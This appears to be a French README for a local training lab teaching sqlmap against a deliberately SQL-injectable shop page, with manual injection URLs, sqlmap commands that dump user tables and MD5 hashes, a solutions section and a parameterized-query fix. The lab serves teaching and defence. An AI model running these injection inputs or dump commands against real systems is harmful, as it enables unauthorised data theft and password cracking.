# Lab 1 : les bases de sqlmap

Une petite boutique dont la page produit est **volontairement vulnérable** à l'injection SQL.
Objectif : retrouver le flag et les comptes utilisateurs avec sqlmap.

> Lance sqlmap uniquement sur ce lab ou sur des systèmes pour lesquels tu as une autorisation.

## Prérequis

- Python 3
- sqlmap : `py -m pip install sqlmap`

## Démarrer le lab

Dans un premier terminal, depuis le dossier `lab-1` :

```powershell
py app.py
```

Ouvre http://127.0.0.1:8000/ puis clique sur un produit. Les commandes suivantes se lancent dans un second terminal.

## Exercices

### 1. Observer la faille à la main

Compare ces trois adresses :

- `http://127.0.0.1:8000/produit?id=1`
- `http://127.0.0.1:8000/produit?id=1'`
- `http://127.0.0.1:8000/produit?id=1 AND 1=2`

Qu'est-ce qui montre que `id` est injectable ?

### 2. Détecter l'injection

```powershell
sqlmap -u "http://127.0.0.1:8000/produit?id=1" --batch
```

- `-u` : l'URL à tester
- `--batch` : accepte les réponses par défaut aux questions

Note le SGBD détecté et les techniques trouvées.

### 3. Lister les tables

```powershell
sqlmap -u "http://127.0.0.1:8000/produit?id=1" --batch --tables
```

SQLite n'a pas plusieurs bases : `--dbs` ne sert à rien ici.

### 4. Lister les colonnes d'une table

```powershell
sqlmap -u "http://127.0.0.1:8000/produit?id=1" --batch -T utilisateurs --columns
```

### 5. Extraire les données

```powershell
sqlmap -u "http://127.0.0.1:8000/produit?id=1" --batch -T utilisateurs --dump
```

sqlmap reconnaît les empreintes MD5 et propose de les casser.

### 6. À toi de jouer

Trouve le flag sans qu'on te donne la commande.

### 7. Comprendre ce que fait sqlmap

```powershell
sqlmap -u "http://127.0.0.1:8000/produit?id=1" --batch --flush-session -v 3
```

- `-v 3` : affiche les charges utiles envoyées
- `--flush-session` : oublie les résultats mémorisés et recommence le test

Tu vois aussi les requêtes arriver dans le terminal du serveur.

## Corriger la faille

Dans [app.py](app.py), remplace la concaténation par une requête paramétrée, puis relance le serveur et sqlmap :

<details>
<summary>Solutions</summary>

**Exercice 1** : l'apostrophe provoque une erreur SQL, et `AND 1=2` fait disparaître le produit. La saisie est donc interprétée comme du SQL.

**Exercice 6** :

```powershell
sqlmap -u "http://127.0.0.1:8000/produit?id=1" --batch -T secrets --dump
```

**Correction** :

```python
requete = "SELECT nom, prix FROM produits WHERE id = ?"
lignes = DB.execute(requete, (identifiant,)).fetchall()
```

</details>
